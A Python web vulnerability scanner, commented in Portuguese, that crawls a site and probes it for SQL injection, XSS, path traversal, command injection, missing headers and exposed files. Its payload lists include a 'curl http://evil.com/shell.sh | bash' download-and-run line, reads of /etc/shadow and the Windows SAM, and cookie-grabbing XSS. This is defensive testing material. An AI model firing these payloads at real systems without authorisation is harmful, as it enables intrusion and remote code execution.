"""
Scanner de Vulnerabilidades para Aplicações Web
Identifica vulnerabilidades do OWASP Top 10
"""

import re
import asyncio
import urllib.parse
from typing import List, Dict, Any, Optional
from dataclasses import dataclass, field
from datetime import datetime, timezone, timedelta
from enum import Enum
import requests
from bs4 import BeautifulSoup
import validators


# Timezone de Brasília (UTC-3)
BRAZIL_TZ = timezone(timedelta(hours=-3))


def get_brasilia_time():
    """Retorna o horário atual de Brasília"""
    return datetime.now(BRAZIL_TZ)


class SeverityLevel(Enum):
    """Níveis de severidade das vulnerabilidades"""
    CRITICAL = "critical"
    HIGH = "high"
    MEDIUM = "medium"
    LOW = "low"
    INFO = "info"



@dataclass
class Vulnerability:
    """Representa uma vulnerabilidade detectada"""
    type: str
    severity: SeverityLevel
    url: str
    parameter: str = ""
    payload: str = ""
    description: str = ""
    evidence: str = ""
    mitigation: str = ""
    cwe: str = ""
    timestamp: str = field(default_factory=lambda: get_brasilia_time().isoformat())


class WebSecurityScanner:
    """Scanner principal de segurança web"""
    
    def __init__(self, target_url: str, max_depth: int = 2, timeout: int = 10):
        self.target_url = target_url
        self.max_depth = max_depth
        self.timeout = timeout
        self.vulnerabilities: List[Vulnerability] = []
        self.visited_urls = set()
        self.forms = []
        
        # Payloads para testes baseados em OWASP Testing Guide v4.2 e PortSwigger Research
        self.sql_payloads = [
            # String-based SQLi
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "' OR '1'='1' #",
            "admin' --",
            "admin' #",
            "admin'/*",
            "' or 1=1--",
            "' or 1=1#",
            "' or 1=1/*",
            "') or '1'='1--",
            "') or ('1'='1--",
            
            # Numeric SQLi
            "1' AND '1'='1",
            "1 OR 1=1",
            "1 OR 1=1--",
            "1' OR '1' = '1",
            
            # UNION-based SQLi
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--",
            "1' UNION SELECT NULL,NULL,NULL--",
            
            # Time-based blind SQLi
            "'; WAITFOR DELAY '0:0:5'--",
            "1'; WAITFOR DELAY '0:0:5'--",
            "' AND SLEEP(5)--",
            "1' AND SLEEP(5)--",
            
            # Boolean-based blind SQLi
            "' AND '1'='1",
            "' AND '1'='2",
            "1' AND '1'='1",
            "1' AND '1'='2"
        ]
        
        self.xss_payloads = [
            # Basic XSS
            "<script>alert('XSS')</script>",
            "<script>alert(1)</script>",
            "<script>alert(document.domain)</script>",
            
            # IMG-based XSS
            "<img src=x onerror=alert('XSS')>",
            "<img src=x onerror=alert(1)>",
            "<img src=x onerror=alert(document.cookie)>",
            
            # SVG-based XSS
            "<svg/onload=alert('XSS')>",
            "<svg/onload=alert(1)>",
            "<svg onload=alert(1)>",
            
            # Event handler XSS
            "javascript:alert('XSS')",
            "javascript:alert(1)",
            "<body onload=alert('XSS')>",
            "<input onfocus=alert(1) autofocus>",
            
            # Encoded XSS
            "\"><script>alert(String.fromCharCode(88,83,83))</script>",
            "%3Cscript%3Ealert('XSS')%3C/script%3E",
            
            # DOM-based XSS
            "'-alert(1)-'",
            "\"-alert(1)-\"",
            
            # Advanced payloads
            "<iframe src='javascript:alert(1)'>",
            "<iframe src=\"data:text/html,<script>alert(1)</script>\">",
            "<details open ontoggle=alert(1)>",
            "<marquee onstart=alert(1)>"
        ]
        
        self.dir_traversal_payloads = [
            # Unix path traversal
            "../../../etc/passwd",
            "../../../../etc/passwd",
            "../../../../../etc/passwd",
            "../../../../../../etc/passwd",
            "../../../etc/shadow",
            
            # Windows path traversal
            "..\\..\\..\\windows\\system32\\config\\sam",
            "..\\..\\..\\windows\\win.ini",
            "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
            
            # Double encoding
            "....//....//....//etc/passwd",
            "....\\\\....\\\\....\\\\windows\\win.ini",
            
            # URL encoding
            "..%2F..%2F..%2Fetc%2Fpasswd",
            "..%2F..%2F..%2Fwindows%2Fwin.ini",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fwindows%2fwin.ini",
            
            # UTF-8 encoding
            "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
            "..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd",
            
            # Null byte injection (legacy)
            "../../../etc/passwd%00",
            "..\\..\\..\\windows\\win.ini%00",
            
            # Absolute paths
            "/etc/passwd",
            "/etc/shadow",
            "C:\\windows\\win.ini",
            "C:\\windows\\system32\\config\\sam"
        ]
        
        self.command_injection_payloads = [
            # Unix command injection
            "; ls -la",
            "| ls -la",
            "&& ls -la",
            "|| ls -la",
            "` ls -la `",
            "$( ls -la )",
            
            # Windows command injection  
            "& dir",
            "| dir",
            "&& dir",
            "|| dir",
            
            # Information gathering
            "; whoami",
            "| whoami",
            "&& whoami",
            "; id",
            "| id",
            "` whoami `",
            "$( whoami )",
            
            # File reading
            "; cat /etc/passwd",
            "| cat /etc/passwd",
            "&& cat /etc/passwd",
            
            # Network testing
            "; ping -c 4 127.0.0.1",
            "| ping -c 4 127.0.0.1",
            "&& ping -c 4 127.0.0.1",
            "& ping -n 4 127.0.0.1",
            "| ping -n 4 127.0.0.1",
            
            # Code execution
            "; curl http://evil.com/shell.sh | bash",
            "; wget http://evil.com/shell.sh -O /tmp/shell.sh",
            
            # Time-based detection
            "; sleep 5",
            "| sleep 5",
            "&& sleep 5",
            "& timeout 5",
            "| timeout 5"
        ]
    
    async def scan(self) -> Dict[str, Any]:
        """Executa o scan completo"""
        print(f"[+] Iniciando scan de {self.target_url}")
        
        start_time = get_brasilia_time()
        
        # Valida a URL
        if not validators.url(self.target_url):
            return {
                "status": "error",
                "message": "URL inválida",
                "target": self.target_url
            }
        
        try:
            # Executa os testes
            await self._crawl_and_analyze(self.target_url, depth=0)
            await self._test_security_headers()
            await self._test_ssl_tls()
            await self._check_sensitive_files()
            
            # Calcula estatísticas
            stats = self._calculate_statistics()
            
            end_time = get_brasilia_time()
            duration = (end_time - start_time).total_seconds()
            
            return {
                "status": "success",
                "target": self.target_url,
                "scan_id": f"scan_{int(start_time.timestamp())}",
                "start_time": start_time.isoformat(),
                "end_time": end_time.isoformat(),
                "duration_seconds": duration,
                "vulnerabilities": [self._vuln_to_dict(v) for v in self.vulnerabilities],
                "statistics": stats,
                "urls_scanned": len(self.visited_urls)
            }
            
        except Exception as e:
            # Imprime stack trace para facilitar debug e retorna mensagem mais informativa
            try:
                import traceback
                traceback.print_exc()
            except Exception:
                pass
            return {
                "status": "error",
                "message": f"{type(e).__name__}: {str(e)}",
                "target": self.target_url
            }
    
    async def _crawl_and_analyze(self, url: str, depth: int):
        """Crawl do site e análise de vulnerabilidades"""
        if depth > self.max_depth or url in self.visited_urls:
            return
        
        self.visited_urls.add(url)
        print(f"[*] Scanning: {url} (depth: {depth})")
        
        try:
            response = requests.get(url, timeout=self.timeout, verify=False)
            soup = BeautifulSoup(response.text, 'html.parser')
            
            # Testa SQL Injection
            await self._test_sql_injection(url)
            
            # Testa XSS
            await self._test_xss(url, soup)
            
            # Testa CSRF
            await self._test_csrf(soup)
            
            # Testa Directory Traversal
            await self._test_directory_traversal(url)
            
            # Testa Command Injection
            await self._test_command_injection(url)
            
            # Testa exposição de informações
            await self._test_information_disclosure(response, soup)
            
            # Coleta formulários para análise
            self._collect_forms(soup, url)
            
            # Continua o crawl
            links = soup.find_all('a', href=True)
            for link in links[:10]:  # Limita para evitar scan excessivo
                next_url = urllib.parse.urljoin(url, link['href'])
                if next_url.startswith(self.target_url):
                    await self._crawl_and_analyze(next_url, depth + 1)
                    
        except Exception as e:
            print(f"[-] Erro ao acessar {url}: {str(e)}")
    
    async def _test_sql_injection(self, url: str):
        """Testa SQL Injection"""
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        
        for param_name in params:
            for payload in self.sql_payloads:
                test_params = params.copy()
                test_params[param_name] = payload
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urllib.parse.urlencode(test_params, doseq=True)}"
                
                try:
                    response = requests.get(test_url, timeout=self.timeout, verify=False)
                    
                    # Detecta erros de SQL baseados em OWASP Testing Guide e database fingerprinting
                    sql_errors = [
                        # MySQL
                        "sql syntax",
                        "mysql_fetch",
                        "mysql_num_rows",
                        "mysql_query",
                        "warning: mysql",
                        "you have an error in your sql syntax",
                        "supplied argument is not a valid mysql",
                        
                        # PostgreSQL
                        "pg_query",
                        "pg_exec",
                        "postgresql query failed",
                        "psql_",
                        "unterminated quoted string",
                        
                        # Microsoft SQL Server
                        "unclosed quotation mark",
                        "quoted string not properly terminated",
                        "microsoft ole db provider for sql server",
                        "microsoft sql native client",
                        "sqlserver jdbc driver",
                        "com.microsoft.sqlserver",
                        "odbc sql server driver",
                        "sqlstate[",
                        
                        # Oracle
                        "ora-01756",
                        "ora-00933",
                        "oracle error",
                        "oracle.jdbc.driver",
                        "oraoledb",
                        
                        # SQLite
                        "sqlite_error",
                        "sqlite3_",
                        "sqlite_exception",
                        "unrecognized token",
                        
                        # Generic SQL errors
                        "sql error",
                        "database error",
                        "syntax error",
                        "query failed",
                        "invalid query",
                        "unexpected end of sql command",
                        "incorrect syntax near",
                        
                        # JDBC/ODBC errors
                        "java.sql.sqlexception",
                        "jdbc",
                        "odbc",
                        
                        # ASP.NET errors
                        "system.data.sqlclient",
                        "system.data.oledb",
                        
                        # PHP errors
                        "mysqli_",
                        "pdo::__construct",
                        "sqlsrv_"
                    ]
                    
                    response_lower = response.text.lower()
                    error_found = False
                    detected_error = ""
                    
                    for error in sql_errors:
                        if error in response_lower:
                            error_found = True
                            detected_error = error
                            break
                    
                    if error_found:
                        self.vulnerabilities.append(Vulnerability(
                            type="SQL Injection",
                            severity=SeverityLevel.CRITICAL,
                            url=url,
                            parameter=param_name,
                            payload=payload,
                            description=f"SQL Injection CRÍTICA detectada no parâmetro '{param_name}'. Esta vulnerabilidade permite que atacantes executem queries SQL arbitrárias no banco de dados, potencialmente levando a: (1) Bypass de autenticação, (2) Acesso não autorizado a dados sensíveis, (3) Modificação/deleção de dados, (4) Execução de comandos no servidor (em casos extremos). OWASP A03:2021 - Injection. CWE-89.",
                            evidence=f"Erro SQL detectado na resposta: '{detected_error}' - indica que input malicioso foi processado pelo interpretador SQL sem sanitização adequada",
                            mitigation="""MITIGAÇÃO CRÍTICA - AÇÃO IMEDIATA NECESSÁRIA:

1. CORREÇÃO IMEDIATA:
   • Substitua TODAS concatenações de SQL por Prepared Statements/Parameterized Queries
   • Python: cursor.execute("SELECT * FROM users WHERE id = ?", (user_id,))
   • PHP: $stmt = $pdo->prepare("SELECT * FROM users WHERE id = :id"); $stmt->execute(['id' => $user_id]);
   • Java: PreparedStatement stmt = conn.prepareStatement("SELECT * FROM users WHERE id = ?"); stmt.setInt(1, userId);

2. VALIDAÇÃO DE ENTRADA (Defense in Depth):
   • Implemente whitelist rigorosa de caracteres permitidos
   • Use tipo de dados correto (int para IDs, não string)
   • Limite tamanho de input
   • Rejeite inputs com caracteres SQL perigosos: ', ", --, /*, ;, etc.

3. ORM SEGURO:
   • Use ORM com proteção built-in: SQLAlchemy (Python), Hibernate (Java), Entity Framework (.NET)
   • Configure ORM corretamente - evite raw queries
   • Exemplo SQLAlchemy: session.query(User).filter(User.id == user_id).first()

4. PRINCÍPIO DO MENOR PRIVILÉGIO:
   • Contas DB devem ter apenas permissões necessárias
   • Read-only quando possível
   • Nunca usar conta sa/root/admin
   • Segregar usuários por funcionalidade

5. WAF E MONITORAMENTO:
   • Implemente WAF com OWASP Core Rule Set
   • ModSecurity, AWS WAF, Cloudflare WAF
   • Configure alerts para padrões SQLi
   • Monitore queries anômalas/lentas

6. TESTES DE SEGURANÇA:
   • SAST: SonarQube, Semgrep, Checkmarx
   • DAST: OWASP ZAP, Burp Suite, Acunetix
   • Pentests regulares focados em injeções

7. DESENVOLVIMENTO SEGURO:
   • Desabilite mensagens de erro detalhadas em produção
   • Retorne erros genéricos para usuário
   • Logue detalhes internamente com contexto
   • Code review obrigatório para queries dinâmicas

REFERÊNCIAS OBRIGATÓRIAS:
• OWASP SQL Injection Prevention: https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
• CWE-89 SQL Injection: https://cwe.mitre.org/data/definitions/89.html
• NIST SP 800-53 SI-10: https://nvd.nist.gov/800-53/Rev4/control/SI-10
• PortSwigger SQL Injection: https://portswigger.net/web-security/sql-injection
• OWASP Testing Guide SQLi: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection

IMPACTO POTENCIAL:
⚠️ CRÍTICO - Acesso total ao banco de dados
⚠️ Vazamento de dados sensíveis (PII, credenciais, cartões)
⚠️ Bypass de autenticação e autorização
⚠️ Modificação/deleção de dados corporativos
⚠️ Execução de código no servidor (SQL Server xp_cmdshell, MySQL UDF)
⚠️ Compliance: violação LGPD, GDPR, PCI-DSS""",
                            cwe="CWE-89"
                        ))
                        break
                            
                except Exception as e:
                    pass
    
    async def _test_xss(self, url: str, soup: BeautifulSoup):
        """Testa Cross-Site Scripting (XSS)"""
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        
        for param_name in params:
            for payload in self.xss_payloads:
                test_params = params.copy()
                test_params[param_name] = payload
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urllib.parse.urlencode(test_params, doseq=True)}"
                
                try:
                    response = requests.get(test_url, timeout=self.timeout, verify=False)
                    
                    # Verifica se o payload foi refletido sem sanitização
                    if payload in response.text:
                        self.vulnerabilities.append(Vulnerability(
                            type="Cross-Site Scripting (XSS)",
                            severity=SeverityLevel.HIGH,
                            url=url,
                            parameter=param_name,
                            payload=payload,
                            description=f"XSS Refletido detectado no parâmetro '{param_name}'. Permite injeção de código JavaScript malicioso que será executado no navegador das vítimas.",
                            evidence=f"Payload '{payload}' foi refletido sem sanitização adequada na resposta HTML",
                            mitigation="""MITIGAÇÃO RECOMENDADA (ALTA PRIORIDADE):
1. IMEDIATO: Implemente sanitização de saída em TODOS os pontos de exibição
2. Use encoding contextual apropriado:
   - HTML Context: &lt; &gt; &amp; &quot; &#x27; /
   - JavaScript Context: Escape Unicode
   - CSS Context: Escape hexadecimal
   - URL Context: URL encoding
3. Configure Content Security Policy (CSP) restritivo:
   Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-{random}'
4. Use bibliotecas de sanitização testadas:
   - DOMPurify (JavaScript)
   - Bleach (Python)
   - OWASP Java Encoder
5. Implemente HttpOnly e Secure flags em cookies
6. Valide e sanitize entrada no lado do servidor
7. Use frameworks modernos com proteção XSS built-in (React, Angular, Vue)
8. Implemente X-XSS-Protection header

EXEMPLO DE CÓDIGO SEGURO (JavaScript):
```javascript
// ERRADO (vulnerável):
element.innerHTML = userInput;

// CORRETO (seguro):
element.textContent = userInput;
// ou use DOMPurify:
element.innerHTML = DOMPurify.sanitize(userInput);
```

HEADERS RECOMENDADOS:
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
Content-Security-Policy: default-src 'self'

REFERÊNCIAS:
- OWASP XSS Prevention Cheat Sheet
- CWE-79: Cross-site Scripting
- PortSwigger Web Security Academy - XSS""",
                            cwe="CWE-79"
                        ))
                        break
                        
                except Exception as e:
                    pass
    
    async def _test_csrf(self, soup: BeautifulSoup):
        """Testa proteção contra CSRF"""
        forms = soup.find_all('form')
        
        for form in forms:
            method = form.get('method', 'get').lower()
            
            if method == 'post':
                # Verifica presença de token CSRF
                has_csrf_token = False
                
                inputs = form.find_all('input')
                for input_field in inputs:
                    name = input_field.get('name', '').lower()
                    if any(token in name for token in ['csrf', 'token', '_token', 'authenticity']):
                        has_csrf_token = True
                        break
                
                if not has_csrf_token:
                    action = form.get('action', 'unknown')
                    self.vulnerabilities.append(Vulnerability(
                        type="Cross-Site Request Forgery (CSRF)",
                        severity=SeverityLevel.MEDIUM,
                        url=action,
                        parameter="form",
                        description=f"Formulário POST sem proteção CSRF detectado. Permite que atacantes executem ações não autorizadas em nome de usuários autenticados.",
                        evidence=f"Nenhum token CSRF encontrado no formulário POST: {action}",
                        mitigation="""MITIGAÇÃO RECOMENDADA (MÉDIA-ALTA PRIORIDADE):
1. IMEDIATO: Implemente tokens CSRF (Synchronizer Token Pattern)
2. Gere token único e imprevisível por sessão
3. Valide token no servidor para cada requisição POST/PUT/DELETE
4. Use SameSite cookie attribute:
   Set-Cookie: session=abc123; SameSite=Strict; Secure; HttpOnly
5. Implemente Double Submit Cookie pattern como alternativa
6. Verifique o header Referer/Origin (defesa em profundidade)
7. Reautentique operações sensíveis (confirmação de senha)
8. Use frameworks com proteção CSRF built-in:
   - Django: {% csrf_token %}
   - Flask: flask-wtf
   - Express: csurf middleware

EXEMPLO DE IMPLEMENTAÇÃO (Python/Flask):
```python
from flask_wtf.csrf import CSRFProtect

app = Flask(__name__)
app.config['SECRET_KEY'] = 'strong-random-key'
csrf = CSRFProtect(app)

# No template:
<form method="POST">
    {{ csrf_token() }}
    <!-- campos do formulário -->
</form>
```

EXEMPLO DE IMPLEMENTAÇÃO (JavaScript):
```javascript
// Gerar token no servidor
const token = crypto.randomBytes(32).toString('hex');
req.session.csrfToken = token;

// Validar no servidor
if (req.body.csrfToken !== req.session.csrfToken) {
    throw new Error('CSRF token inválido');
}
```

SAMESITE COOKIE CONFIG:
Set-Cookie: sessionid=xxx; SameSite=Lax; Secure; HttpOnly

REFERÊNCIAS:
- OWASP CSRF Prevention Cheat Sheet
- CWE-352: Cross-Site Request Forgery
- RFC 6749 (OAuth 2.0) state parameter""",
                        cwe="CWE-352"
                    ))
    
    async def _test_directory_traversal(self, url: str):
        """Testa Directory Traversal"""
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        
        for param_name in params:
            for payload in self.dir_traversal_payloads:
                test_params = params.copy()
                test_params[param_name] = payload
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urllib.parse.urlencode(test_params, doseq=True)}"
                
                try:
                    response = requests.get(test_url, timeout=self.timeout, verify=False)
                    
                    # Procura por sinais de leitura de arquivo
                    file_indicators = [
                        "root:x:",  # /etc/passwd
                        "[boot loader]",  # Windows boot.ini
                        "administrator:",
                        "bin/bash"
                    ]
                    
                    for indicator in file_indicators:
                        if indicator in response.text.lower():
                            self.vulnerabilities.append(Vulnerability(
                                type="Directory Traversal",
                                severity=SeverityLevel.HIGH,
                                url=url,
                                parameter=param_name,
                                payload=payload,
                                description=f"Directory Traversal (Path Traversal) detectado no parâmetro '{param_name}'. Permite acesso não autorizado a arquivos e diretórios fora do diretório web root.",
                                evidence=f"Conteúdo de arquivo sensível do sistema foi exposto na resposta (ex: /etc/passwd, boot.ini)",
                                mitigation="""MITIGAÇÃO RECOMENDADA (ALTA PRIORIDADE):
1. IMEDIATO: Implemente validação rigorosa de caminhos de arquivo
2. Use whitelist de arquivos/diretórios permitidos
3. Normalize e canonicalize caminhos antes de usar:
   ```python
   import os
   safe_path = os.path.realpath(user_input)
   if not safe_path.startswith(ALLOWED_DIR):
       raise SecurityError("Acesso negado")
   ```
4. Remova ou bloqueie sequências perigosas:
   - ../ (navegação de diretório)
   - ..\\ (Windows)
   - Encodings: %2e%2e%2f, ..%c0%af
5. Use Path APIs seguras do framework:
   - pathlib (Python)
   - path.join() com validação
6. Implemente chroot jail em sistemas Unix
7. Configure permissões restritivas no filesystem
8. Rode aplicação com least privilege
9. Implemente logging de tentativas de acesso

EXEMPLO DE CÓDIGO SEGURO (Python):
```python
import os
from pathlib import Path

UPLOAD_DIR = "/var/www/uploads"

def get_safe_path(filename):
    # Remove caracteres perigosos
    safe_name = os.path.basename(filename)
    
    # Constrói caminho absoluto
    full_path = Path(UPLOAD_DIR) / safe_name
    full_path = full_path.resolve()
    
    # Verifica se está dentro do diretório permitido
    if not str(full_path).startswith(UPLOAD_DIR):
        raise ValueError("Path traversal detectado")
    
    return full_path
```

BLACKLIST A EVITAR (use whitelist!):
- ../
- ..\\
- %2e%2e%2f
- %252e%252e%252f
- ..%c0%af
- ..%ef%bc%8f

REFERÊNCIAS:
- OWASP Path Traversal
- CWE-22: Path Traversal
- CAPEC-126: Path Traversal""",
                                cwe="CWE-22"
                            ))
                            break
                            
                except Exception as e:
                    pass
    
    async def _test_command_injection(self, url: str):
        """Testa Command Injection"""
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        
        for param_name in params:
            for payload in self.command_injection_payloads:
                test_params = params.copy()
                test_params[param_name] = payload
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urllib.parse.urlencode(test_params, doseq=True)}"
                
                try:
                    response = requests.get(test_url, timeout=self.timeout, verify=False)
                    
                    # Procura por evidências de execução de comando
                    command_indicators = [
                        "uid=",
                        "gid=",
                        "groups=",
                        "root:",
                        "bin/bash",
                        "ping statistics"
                    ]
                    
                    for indicator in command_indicators:
                        if indicator in response.text.lower():
                            self.vulnerabilities.append(Vulnerability(
                                type="Command Injection",
                                severity=SeverityLevel.CRITICAL,
                                url=url,
                                parameter=param_name,
                                payload=payload,
                                description=f"Command Injection detectado no parâmetro '{param_name}'",
                                evidence=f"Saída de comando do sistema encontrada na resposta",
                                mitigation="Nunca execute comandos do sistema com input do usuário",
                                cwe="CWE-78"
                            ))
                            break
                            
                except Exception as e:
                    pass
    
    async def _test_information_disclosure(self, response: requests.Response, soup: BeautifulSoup):
        """Testa exposição de informações sensíveis"""
        # Verifica headers que revelam versões
        dangerous_headers = ['X-Powered-By', 'Server', 'X-AspNet-Version']
        
        for header in dangerous_headers:
            if header in response.headers:
                self.vulnerabilities.append(Vulnerability(
                    type="Information Disclosure",
                    severity=SeverityLevel.LOW,
                    url=response.url,
                    description=f"Header '{header}' expõe informações do servidor",
                    evidence=f"{header}: {response.headers[header]}",
                    mitigation=f"Remova ou oculte o header '{header}'",
                    cwe="CWE-200"
                ))
        
        # Verifica comentários HTML com informações sensíveis
        comments = soup.find_all(string=lambda text: isinstance(text, str) and '<!--' in str(text))
        
        sensitive_patterns = [
            r'password',
            r'api[_-]?key',
            r'secret',
            r'token',
            r'credential',
            r'username',
            r'admin'
        ]
        
        for comment in comments:
            comment_text = str(comment).lower()
            for pattern in sensitive_patterns:
                if re.search(pattern, comment_text):
                    self.vulnerabilities.append(Vulnerability(
                        type="Information Disclosure",
                        severity=SeverityLevel.MEDIUM,
                        url=response.url,
                        description="Comentário HTML contém informações sensíveis",
                        evidence=str(comment)[:200],
                        mitigation="Remova comentários com informações sensíveis do código de produção",
                        cwe="CWE-200"
                    ))
                    break
    
    async def _test_security_headers(self):
        """Testa headers de segurança"""
        try:
            response = requests.get(self.target_url, timeout=self.timeout, verify=False)
            
            security_headers = {
                'Strict-Transport-Security': 'HSTS não configurado',
                'X-Frame-Options': 'Proteção contra Clickjacking ausente',
                'X-Content-Type-Options': 'MIME-type sniffing não bloqueado',
                'Content-Security-Policy': 'CSP não configurado',
                'X-XSS-Protection': 'XSS Protection não configurado',
                'Referrer-Policy': 'Referrer Policy não configurado'
            }
            
            for header, message in security_headers.items():
                if header not in response.headers:
                    self.vulnerabilities.append(Vulnerability(
                        type="Missing Security Headers",
                        severity=SeverityLevel.MEDIUM,
                        url=self.target_url,
                        description=message,
                        evidence=f"Header '{header}' não encontrado",
                        mitigation=f"Configure o header '{header}' no servidor",
                        cwe="CWE-693"
                    ))
                    
        except Exception as e:
            print(f"[-] Erro ao testar security headers: {str(e)}")
    
    async def _test_ssl_tls(self):
        """Testa configuração SSL/TLS"""
        if not self.target_url.startswith('https://'):
            self.vulnerabilities.append(Vulnerability(
                type="Insecure Transport",
                severity=SeverityLevel.HIGH,
                url=self.target_url,
                description="Site não usa HTTPS",
                evidence="URL usa HTTP ao invés de HTTPS",
                mitigation="Configure certificado SSL/TLS e force HTTPS",
                cwe="CWE-319"
            ))
    
    async def _check_sensitive_files(self):
        """Verifica exposição de arquivos sensíveis"""
        sensitive_paths = [
            '/.git/config',
            '/.env',
            '/config.php',
            '/web.config',
            '/phpinfo.php',
            '/.htaccess',
            '/robots.txt',
            '/sitemap.xml',
            '/backup.sql',
            '/database.sql',
            '/.DS_Store',
            '/composer.json',
            '/package.json'
        ]
        
        parsed = urllib.parse.urlparse(self.target_url)
        base_url = f"{parsed.scheme}://{parsed.netloc}"
        
        for path in sensitive_paths:
            try:
                test_url = base_url + path
                response = requests.get(test_url, timeout=5, verify=False)
                
                if response.status_code == 200:
                    self.vulnerabilities.append(Vulnerability(
                        type="Sensitive File Exposure",
                        severity=SeverityLevel.MEDIUM if path in ['/robots.txt', '/sitemap.xml'] else SeverityLevel.HIGH,
                        url=test_url,
                        description=f"Arquivo sensível acessível: {path}",
                        evidence=f"HTTP {response.status_code}",
                        mitigation=f"Remova ou restrinja acesso ao arquivo {path}",
                        cwe="CWE-548"
                    ))
                    
            except Exception:
                pass
    
    def _collect_forms(self, soup: BeautifulSoup, url: str):
        """Coleta formulários para análise"""
        forms = soup.find_all('form')
        
        for form in forms:
            form_data = {
                'url': url,
                'action': form.get('action', ''),
                'method': form.get('method', 'get'),
                'inputs': []
            }
            
            for input_field in form.find_all('input'):
                form_data['inputs'].append({
                    'name': input_field.get('name', ''),
                    'type': input_field.get('type', 'text'),
                    'value': input_field.get('value', '')
                })
            
            self.forms.append(form_data)
    
    def _calculate_statistics(self) -> Dict[str, Any]:
        """Calcula estatísticas das vulnerabilidades"""
        stats = {
            'total': len(self.vulnerabilities),
            'by_severity': {
                'critical': 0,
                'high': 0,
                'medium': 0,
                'low': 0,
                'info': 0
            },
            'by_type': {},
            'risk_score': 0
        }
        
        severity_weights = {
            SeverityLevel.CRITICAL: 10,
            SeverityLevel.HIGH: 7,
            SeverityLevel.MEDIUM: 4,
            SeverityLevel.LOW: 2,
            SeverityLevel.INFO: 1
        }
        
        for vuln in self.vulnerabilities:
            # Conta por severidade
            stats['by_severity'][vuln.severity.value] += 1
            
            # Conta por tipo
            if vuln.type not in stats['by_type']:
                stats['by_type'][vuln.type] = 0
            stats['by_type'][vuln.type] += 1
            
            # Calcula risk score
            stats['risk_score'] += severity_weights[vuln.severity]
        
        # Normaliza risk score (0-100)
        if stats['total'] > 0:
            stats['risk_score'] = min(100, (stats['risk_score'] / stats['total']) * 10)
        
        return stats
    
    def _vuln_to_dict(self, vuln: Vulnerability) -> Dict[str, Any]:
        """Converte vulnerabilidade para dicionário"""
        return {
            'type': vuln.type,
            'severity': vuln.severity.value,
            'url': vuln.url,
            'parameter': vuln.parameter,
            'payload': vuln.payload,
            'description': vuln.description,
            'evidence': vuln.evidence,
            'mitigation': vuln.mitigation,
            'cwe': vuln.cwe,
            'timestamp': vuln.timestamp
        }


# Função auxiliar para executar o scan
async def run_scan(target_url: str, max_depth: int = 2) -> Dict[str, Any]:
    """Executa um scan de segurança"""
    scanner = WebSecurityScanner(target_url, max_depth=max_depth)
    return await scanner.scan()


if __name__ == "__main__":
    # Teste standalone
    import sys
    
    if len(sys.argv) < 2:
        print("Uso: python scanner.py <url>")
        sys.exit(1)
    
    target = sys.argv[1]
    result = asyncio.run(run_scan(target))
    
    print("\n" + "="*60)
    # Resultado pode ser um dict de erro
    if isinstance(result, dict) and result.get('status') == 'success' and 'statistics' in result:
        print(f"Scan completo: {result['statistics']['total']} vulnerabilidades encontradas")
        print(f"Risk Score: {result['statistics']['risk_score']:.2f}/100")
    else:
        # Mostra mensagem de erro quando presente
        msg = result.get('message') if isinstance(result, dict) else str(result)
        print(f"Scan terminou com erro: {msg}")
    print("="*60)
